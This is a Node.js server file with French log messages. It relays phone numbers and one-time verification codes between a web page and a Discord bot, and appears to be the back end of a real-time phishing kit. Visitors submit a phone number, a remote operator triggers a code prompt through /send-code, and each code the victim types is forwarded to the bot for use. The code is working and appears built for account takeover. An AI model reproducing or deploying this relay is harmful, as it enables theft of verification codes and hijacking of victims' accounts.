const express = require('express');
const { createServer } = require('http');
const { WebSocketServer } = require('ws');
const app = express();
const server = createServer(app);
const wss = new WebSocketServer({ server });

app.use(express.json());
app.use(express.static(__dirname));

const sessions = new Map();
const botClients = new Set();
const pendingBotMessages = [];

function sendToBot(payload) {
  const serialized = JSON.stringify(payload);
  let sent = false;

  for (const client of botClients) {
    if (client.readyState === 1) {
      client.send(serialized);
      sent = true;
    }
  }

  if (!sent) {
    if (pendingBotMessages.length >= 50) {
      pendingBotMessages.shift();
    }
    pendingBotMessages.push(serialized);
    console.warn('⚠️ Aucun bot connecté, message mis en file d\'attente:', payload.type);
  }

  return sent;
}

app.get('/', (req, res) => res.sendFile(__dirname + '/index.html'));

app.get('/send-code', (req, res) => {
  const { phone, code } = req.query;
  console.log('📤 Requête send-code:', phone);
  const session = sessions.get(phone);
  if (session && session.ws && session.ws.readyState === 1) {
    session.ws.send(JSON.stringify({ type: 'code-received', phone, code: code || null }));
    console.log('✅ Ouverture saisie de code envoyée au navigateur');
    return res.json({ success: true });
  }
  console.log('❌ Session introuvable pour', phone);
  console.log('Sessions actuelles:', [...sessions.keys()]);
  return res.status(404).json({ error: 'Session introuvable' });
});

app.get('/verify-code', (req, res) => {
  const { phone, result } = req.query;
  console.log('📤 Requête verify-code:', phone, result);
  const session = sessions.get(phone);
  if (session && session.ws && session.ws.readyState === 1) {
    session.ws.send(JSON.stringify({ type: 'code-result', phone, result }));
    console.log('✅ Résultat envoyé au navigateur');
    return res.json({ success: true });
  }
  console.log('❌ Session introuvable pour', phone);
  return res.status(404).json({ error: 'Session introuvable' });
});

wss.on('connection', (ws) => {
  console.log('🔗 WebSocket connecté');

  // Ping/pong pour maintenir la connexion
  ws.isAlive = true;
  ws.on('pong', () => {
    ws.isAlive = true;
  });

  ws.on('message', (message) => {
    let data;
    try {
      data = JSON.parse(message.toString());
    } catch (err) {
      console.error('❌ Message WebSocket invalide:', err.message);
      return;
    }

    console.log('📨 Message reçu:', data);

    if (data.type === 'register-bot') {
      botClients.add(ws);
      console.log('🤖 Bot Discord enregistré sur WebSocket');
      while (pendingBotMessages.length > 0 && ws.readyState === 1) {
        ws.send(pendingBotMessages.shift());
      }
      return;
    }

    if (data.type === 'resume-session' && data.phone) {
      sessions.set(data.phone, { ws });
      console.log('🔄 Session reprise pour', data.phone);
      return;
    }

    if (data.type === 'send-number') {
      sessions.set(data.phone, { ws });
      console.log('✅ Session créée pour', data.phone);
      sendToBot({ type: 'new-number', phone: data.phone, meta: data.meta || null });
      console.log('📱 Numéro transmis au bot');
      return;
    }

    if (data.type === 'code-entered') {
      if (data.phone) {
        sessions.set(data.phone, { ws });
      }
      console.log('🔐 Code saisi:', data.code, 'pour', data.phone);
      sendToBot({ type: 'code-entered', phone: data.phone, code: data.code });
      return;
    }

    if (data.type === 'verify-code') {
      const { phone, code } = data;
      if (phone) {
        sessions.set(phone, { ws });
      }
      console.log('🔐 Code saisi (verify-code):', code, 'pour', phone);
      sendToBot({ type: 'code-entered', phone, code });
    }
  });

  ws.on('close', () => {
    console.log('🔌 WebSocket fermé');
    botClients.delete(ws);
    for (const [phone, session] of sessions.entries()) {
      if (session.ws === ws) {
        sessions.delete(phone);
        console.log('🗑️  Session supprimée pour', phone);
      }
    }
  });
});

// Vérifier les connexions mortes toutes les 30 secondes
setInterval(() => {
  wss.clients.forEach((ws) => {
    if (ws.isAlive === false) return ws.terminate();
    ws.isAlive = false;
    ws.ping();
  });
}, 30000);

server.listen(process.env.PORT || 3000, '0.0.0.0', () => {
  console.log(`🌐 Serveur démarré sur le port ${process.env.PORT || 3000}`);
  // Lance le bot dans le même process si le token est présent
  if (process.env.DISCORD_TOKEN) {
    try {
      require('./bot.js');
      console.log('🤖 Bot Discord démarré');
    } catch(e) {
      console.error('❌ Erreur bot:', e.message);
    }
  } else {
    console.warn('⚠️  DISCORD_TOKEN manquant — bot non démarré');
  }
});